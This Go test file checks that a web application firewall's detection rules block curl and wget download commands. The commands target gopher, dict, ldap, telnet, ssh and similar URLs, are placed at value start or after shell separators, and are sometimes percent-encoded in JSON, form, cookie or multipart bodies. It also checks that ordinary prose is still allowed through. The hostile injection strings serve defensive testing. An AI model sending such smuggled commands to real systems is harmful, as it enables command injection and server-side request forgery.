package app

import (
	"bytes"
	"context"
	"mime/multipart"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strings"
	"testing"
)

// TestDownloadCommandSchemesBlocked covers the download-command rules of the
// detection pack (600110, class shell-commands, and 600193, class
// value-start-commands) for the transfer schemes beyond the web and plain
// file-transfer ones: a download command that fetches a URL in one of the
// further schemes curl reads — at the start of a value or behind a shell
// separator, plain or percent-encoded in a placement no parser decodes —
// must reach the blocking evaluation in Block mode through the pack's
// anomaly-score contribution.
func TestDownloadCommandSchemesBlocked(t *testing.T) {
	t.Parallel()
	a, runtime, options := packRuntime(t)
	for name, test := range map[string]struct {
		contentType, body string
		headers           map[string]string
	}{
		"gopher at value start":  {beaconType, "curl gopher://example.com/a", nil},
		"dict at value start":    {beaconType, "curl dict://example.com:2628/x", nil},
		"ldap at value start":    {beaconType, "curl ldap://example.com:389/x", nil},
		"telnet at value start":  {beaconType, "curl telnet://example.com:23", nil},
		"imap at value start":    {beaconType, "curl imap://example.com/x", nil},
		"smtp at value start":    {beaconType, "curl smtp://example.com:25", nil},
		"rtsp at value start":    {beaconType, "curl rtsp://example.com/a", nil},
		"ssh at value start":     {beaconType, "curl ssh://example.com/x", nil},
		"sftp at value start":    {beaconType, "wget sftp://example.com/x", nil},
		"smb at value start":     {beaconType, "curl smb://example.com/x", nil},
		"mqtt at value start":    {beaconType, "curl mqtt://example.com/x", nil},
		"options then scheme":    {beaconType, "curl -o /tmp/x gopher://example.com/a", nil},
		"upper case scheme":      {beaconType, "curl GOPHER://example.com/a", nil},
		"upper case spelling":    {beaconType, "CURL DICT://EXAMPLE.COM:2628/X", nil},
		"scheme in json":         {"application/json", `{"data":"curl gopher://example.com/shell.sh"}`, nil},
		"scheme in form":         {"application/x-www-form-urlencoded", "data=curl%20gopher%3A%2F%2Fexample.com%2Fa", nil},
		"scheme in cookie":       {beaconType, "value", map[string]string{"Cookie": "data=curl%20gopher%3A%2F%2Fexample.com%2Fa"}},
		"scheme in xml":          {"text/xml", "<r><data>curl gopher://example.com/a</data></r>", nil},
		"gopher after semicolon": {beaconType, "a;curl gopher://example.com/a", nil},
		"dict after pipe":        {beaconType, "x|wget dict://example.com:2628/x", nil},
		"ldap after ampersand":   {beaconType, "y&fetch ldap://example.com:389/x", nil},
		"telnet in substitution": {beaconType, "run $(curl telnet://example.com:23)", nil},
		"rtsp in backticks":      {beaconType, "run `curl rtsp://example.com/a`", nil},
		"separator upper case":   {beaconType, "a;CURL GOPHER://EXAMPLE.COM/A", nil},
		"separator with options": {beaconType, "a;curl -s --max-time 5 gopher://example.com/a", nil},
	} {
		result, blocked := inspectBeaconWith(a, runtime, options, beaconRequest(test.contentType, test.body, test.headers))
		if !blocked {
			t.Errorf("%s: the value reached the application (rules %v, inspection %q)", name, result.RuleIDs, result.Inspection)
			continue
		}
		packHit := false
		for _, id := range result.RuleIDs {
			packHit = packHit || detectionPackBand(id)
		}
		if !packHit {
			t.Errorf("%s: blocked without a pack rule (rules %v)", name, result.RuleIDs)
		}
	}
}

// TestDownloadCommandSchemesEncodedPlacements pins the same shapes in the
// placements no request parser percent-decodes: multipart parts, JSON
// strings and text bodies carrying the already-encoded value.
func TestDownloadCommandSchemesEncodedPlacements(t *testing.T) {
	t.Parallel()
	a, runtime, options := packRuntime(t)
	shapes := map[string]string{
		"gopher at value start":  "curl gopher://example.com/a",
		"dict at value start":    "curl dict://example.com:2628/x",
		"ssh at value start":     "curl ssh://example.com/x",
		"gopher after separator": "a;curl gopher://example.com/a",
		"dict after separator":   "x|wget dict://example.com:2628/x",
		"separator upper case":   "a;CURL GOPHER://EXAMPLE.COM/A",
	}
	placements := map[string]func(encoded string) (string, string){
		"multipart": func(encoded string) (string, string) {
			var body bytes.Buffer
			w := multipart.NewWriter(&body)
			fw, e := w.CreateFormField("payload")
			if e != nil {
				t.Fatal(e)
			}
			if _, e = fw.Write([]byte(encoded)); e != nil {
				t.Fatal(e)
			}
			if e = w.Close(); e != nil {
				t.Fatal(e)
			}
			return body.String(), w.FormDataContentType()
		},
		"json": func(encoded string) (string, string) {
			return `{"payload":"` + encoded + `"}`, "application/json"
		},
		"text": func(encoded string) (string, string) {
			return "payload=" + encoded, beaconType
		},
	}
	for name, payload := range shapes {
		encoded := url.PathEscape(payload)
		for placement, build := range placements {
			body, contentType := build(encoded)
			r := httptest.NewRequestWithContext(context.Background(), "POST", "http://heldout.test/submit", strings.NewReader(body))
			r.Header.Set("Content-Type", contentType)
			r.Header.Set("User-Agent", "Aegis-efficacy-heldout/1.0")
			r.Header.Set("Accept", "text/html")
			result, blocked, _ := a.inspectManaged(runtime, options, r, netip.MustParseAddr("198.51.100.1"), true)
			if !blocked {
				t.Errorf("%s in %s: the value reached the application (rules %v)", name, placement, result.RuleIDs)
				continue
			}
			packHit := false
			for _, id := range result.RuleIDs {
				packHit = packHit || detectionPackBand(id)
			}
			if !packHit {
				t.Errorf("%s in %s: blocked without a pack rule (rules %v)", name, placement, result.RuleIDs)
			}
		}
	}
}

// TestDownloadCommandSchemesProseAllowed pins the prose the widened rules
// must keep passing: sentences and addresses that name the transfer schemes
// without a download command in front of the URL.
func TestDownloadCommandSchemesProseAllowed(t *testing.T) {
	t.Parallel()
	a, runtime, options := packRuntime(t)
	for name, test := range map[string]struct {
		contentType, body string
	}{
		"protocol history":        {beaconType, "The gopher protocol is older than the web"},
		"address in a sentence":   {beaconType, "Download it with curl, then read gopher://example.com/a for the details"},
		"address after semicolon": {beaconType, "Fetch the manual with wget; gopher://example.com/a is its address"},
		"clone address":           {beaconType, "ssh://example.com/x is the clone address for the repository"},
		"mail addresses":          {beaconType, "The mail client speaks imap://example.com and smtp://example.com"},
		"directory address":       {beaconType, "See ldap://example.com:389/x for the directory address"},
		"documentation mention":   {beaconType, "curl --help; the transfer schemes are listed there"},
		"streaming address":       {beaconType, "The camera serves rtsp://example.com:8554/live"},
		"file share address":      {beaconType, "Mount smb://example.com/share from the file manager"},
	} {
		result, blocked := inspectBeaconWith(a, runtime, options, beaconRequest(test.contentType, test.body, nil))
		if blocked {
			t.Errorf("%s: prose refused (rules %v, waived %v)", name, result.RuleIDs, result.ProseWaived)
		}
	}
}
